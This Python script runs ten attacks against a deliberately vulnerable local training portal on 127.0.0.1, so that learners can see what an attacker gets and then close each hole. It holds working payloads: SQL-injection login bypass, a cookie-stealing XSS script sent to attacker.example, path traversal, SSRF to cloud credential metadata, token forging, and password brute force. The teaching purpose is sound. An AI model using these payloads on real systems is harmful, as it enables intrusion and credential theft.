"""Ten attacks on the portal that runs on your own computer (python run.py). See what the attacker gets, then close the hole.

    python attack.py list       what is tried
    python attack.py 3          one attack
    python attack.py all        all of them

This program talks only to 127.0.0.1. Doing such things to a system of somebody else without a written permission is a crime, also "only to look".
"""
import argparse
import base64
import hashlib
import hmac
import json
import sys
import urllib.error
import urllib.request

ADDRESS = "http://127.0.0.1:8600"
KEYS = "http://127.0.0.1:8601/latest/meta-data/iam/security-credentials/portal-server"
WORDS = ["123456", "password", "admin", "welcome1", "qwerty", "secret", "meridian", "portal", "supplier", "sunrise123", "diwali2024", "monsoon2024", "india123", "letmein"]


def ask(method: str, path: str, body: dict | None = None, token: str = "") -> tuple[int, str]:
    request = urllib.request.Request(ADDRESS + path, json.dumps(body).encode() if body is not None else None, {"Content-Type": "application/json", "Authorization": f"Bearer {token}"}, method=method)
    try:
        with urllib.request.urlopen(request, timeout=10) as answer:
            return answer.status, answer.read().decode()
    except urllib.error.HTTPError as error:
        return error.code, error.read().decode()


def log_in(ask, name: str = "asha", password: str = "sunrise123") -> str:
    status, text = ask("POST", "/login", {"name": name, "password": password})
    return json.loads(text)["token"] if status == 200 else ""


def seal(claims: dict, secret: str) -> str:
    body = base64.urlsafe_b64encode(json.dumps(claims).encode()).decode()
    return body + "." + hmac.new(secret.encode(), body.encode(), "sha256").hexdigest()


# Each function returns what the attacker got, or None.

def hole_1(ask) -> str | None:
    """Log in without a password. The name contains a piece of SQL"""
    token = log_in(ask, "neha' --", "whatever")
    return "I am logged in as neha (staff), and I do not know her password" if token else None


def hole_2(ask) -> str | None:
    """Look at the invoice of another supplier. I only change the number in the address"""
    status, text = ask("GET", "/invoices/102", token=log_in(ask))
    return f"asha reads an invoice of Ravi Kitchenware: {text[:90]}" if status == 200 and "RK-0077" in text else None


def hole_3(ask) -> str | None:
    """Send a message that contains a program. It runs in the browser of the staff"""
    ask("POST", "/messages", {"text": "Hello <script>fetch('https://attacker.example/?'+document.cookie)</script>"}, log_in(ask))
    status, page = ask("GET", "/staff/messages", token=log_in(ask, "neha", "Vf9#kelp-Tram-61"))
    return "my <script> stands in the page of the staff, their browser will run it" if status == 200 and "<script>" in page else None


def hole_4(ask, stolen: list[str] | None = None) -> str | None:
    """Somebody stole a backup of the database. How long do the passwords stay secret?"""
    if stolen is None:
        import sqlite3

        import portal
        stolen = [r[0] for r in sqlite3.connect(portal.DB).execute("SELECT password FROM users")]
    found = [w for w in WORDS for s in stolen if hashlib.md5(w.encode()).hexdigest() == s]
    return f"{len(found)} of {len(stolen)} passwords after a few milliseconds: {', '.join(found)}" if found else None


def hole_5(ask) -> str | None:
    """Guess the secret that signs the tokens, on my own computer. Then make a token for myself"""
    body, _, sign = log_in(ask).partition(".")
    for word in WORDS:
        if hmac.new(word.encode(), body.encode(), "sha256").hexdigest() == sign:
            status, _ = ask("GET", "/staff/messages", token=seal({"id": 1, "role": "staff"}, word))
            return f'the secret is "{word}". With it I made myself a member of the staff' if status == 200 else None
    return None


def hole_6(ask) -> str | None:
    """Download a file that is not meant for me: ../settings.env"""
    status, text = ask("GET", "/download?file=../settings.env")
    return f"the settings of the server: {text.strip()}" if status == 200 and "PASSWORD" in text else None


def hole_7(ask) -> str | None:
    """Let the server fetch a "picture" from a place that only the server can reach"""
    status, text = ask("POST", "/logo", {"url": KEYS}, log_in(ask))
    return f"the AWS keys of the server: {json.loads(text)['preview'][:75]}..." if status == 200 and "AccessKeyId" in text else None


def hole_8(ask) -> str | None:
    """Change my phone number, and by the way also my role"""
    ask("PATCH", "/me", {"phone": "9811111111", "role": "staff"}, log_in(ask))
    now = json.loads(ask("GET", "/me", token=log_in(ask))[1])
    return "asha is staff now" if now["role"] == "staff" else None


def hole_9(ask) -> str | None:
    """Try passwords until one fits"""
    tries = 0
    for n in range(40):
        for word in WORDS if n == 39 else [f"wrong-{n}-{i}" for i in range(2)]:
            tries += 1
            if log_in(ask, "ravi", word):
                return f'ravi has the password "{word}", found after {tries} tries, and nobody stopped me'
    return None


def hole_10(ask) -> str | None:
    """Look for a forgotten door for programmers, and make the server stumble"""
    status, text = ask("GET", "/debug/config")
    stumble = ask("POST", "/login", {"name": "asha"})[1]
    got = (["a page with all secrets"] if status == 200 and "secret" in text else []) + (["the source code in an error message"] if "Traceback" in stumble or "trace" in stumble else [])
    return " and ".join(got) or None


HOLES = {n: globals()[f"hole_{n}"] for n in range(1, 11)}


def main() -> None:
    p = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("what", help="list, all, or a number from 1 to 10")
    what = p.parse_args().what
    if what == "list":
        for n, hole in HOLES.items():
            print(f"{n:2}. {hole.__doc__}")
        return
    chosen = HOLES if what == "all" else {int(what): HOLES[int(what)]} if what.isdigit() and int(what) in HOLES else p.error("say list, all, or a number from 1 to 10")
    try:
        ask("GET", "/docs")
    except urllib.error.URLError:
        sys.exit("The portal does not run. In another terminal: python run.py")
    won = 0
    for n, hole in chosen.items():
        got = hole(ask)
        won += got is not None
        print(f"{n:2}. {hole.__doc__}\n    {'OPEN    ' + got if got else 'closed'}")
    print(f"\n{won} of {len(chosen)} open")


if __name__ == "__main__":
    main()
